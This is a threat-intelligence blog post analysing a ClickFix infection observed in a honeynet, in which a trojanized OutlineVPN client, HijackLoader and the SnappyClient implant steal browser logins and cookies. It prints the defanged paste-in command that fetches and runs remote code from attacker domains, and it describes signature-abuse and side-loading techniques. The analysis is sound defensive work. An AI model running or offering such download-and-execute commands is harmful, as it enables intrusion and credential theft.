---
title: ClickFix to SnappyClient Trojanized OutlineVPN Client and Three Signed Binaries
date: 2026-12-15
categories: [CYBERSECURITY]
tags: [MALWARE,OUTLINEVPN,SNAPPYCLIENT,CYBERSECURITY]
---

## ClickFix to SnappyClient: Trojanized OutlineVPN Client and Three Signed Binaries

A user in one of our honeynets visited a law firm's website, saw a fake verification prompt, and pasted one line into an admin terminal. Just over two minutes later, the browser's saved logins and cookies were packed up and leaving the network. Then the malware settled in, and we watched it for 121 hours. 🚨

At 19:04, Chrome loaded adplaw[.]com, a compromised WordPress site. The page pulled content from worktogetherr[.]com, and ten seconds later, the browser called polygon.drpc[.]org, a public Polygon RPC endpoint. A law firm's website has no reason to talk to a blockchain. That pattern is consistent with EtherHiding, where the injected script reads its next stage from a smart contract. The fake verification page told the user to open an admin terminal. At 19:05:04, this command ran: `cmd /c "curl -sL hXXps://worktogetherr[.]com/OT >nul";iex(irm ocaoaooaevcian[.]com/h);exit`

The script that landed in %TEMP% is a copy of persistcheck.ps1, the Windows Persistence Checker by GitHub user *cwsecur1ty*. That is a real, legitimate tool for finding malware persistence. The attacker kept the header, the author credit, and the registry scanning code, then spliced in four functions with names like Sync-AuditBaseline and Invoke-AuditRemediation. Those four functions sleep 20 seconds, download *Outline.zip* (87.5 MB) from ocaoaooaevcian[.]com, unpack it to a random folder in the user profile, and launch it through a scheduled task that exists for eight seconds. Then the script runs the genuine persistence scan as cover. 🛡️

Outline.exe is a 130 MB Electron app, version 1.10.1, with a valid Jigsaw Operations LLC signature. Authenticode covers the executable but not the JavaScript in its resources, so the attacker swapped the app code and kept the signature. Within seconds, it wrote a Run key (electron.app.Outline), pulled a 7.4 MB bundle from ehoieaeetoold[.]com, and started beaconing. It checked in 2,280 times over the operation at a median of 182 seconds, with almost no jitter. 📈

The bundle held OptMatrix.exe, which is Microsoft's signed topoedit.exe under a new name, and an unsigned tedutil.dll for it to side load. That is HijackLoader. It copied itself to C:\ProgramData\DutekBot\, then started SignExplorer32.exe, a validly signed copy of Hearthstone Deck Tracker, and ran the payload inside it. The payload is SnappyClient (Group-IB calls it SilabRAT), a C++ implant first documented by Zscaler in March 2026. It keeps one encrypted control session and opens data sessions on a second port. Ours matched the published pattern exactly: control on 3333, data on 3334. At 19:07:17, a control session opens to 207[.]246.98[.]204:3333. A remote thread lands in Chrome's network service. One second later, Chrome's elevation_service.exe starts. That is the App-Bound Encryption bypass happening in real time. 🔍

To read the complete article see: [Read full article](https://blog.deception.pro/blog/clickfix-snappyclient-dec2026)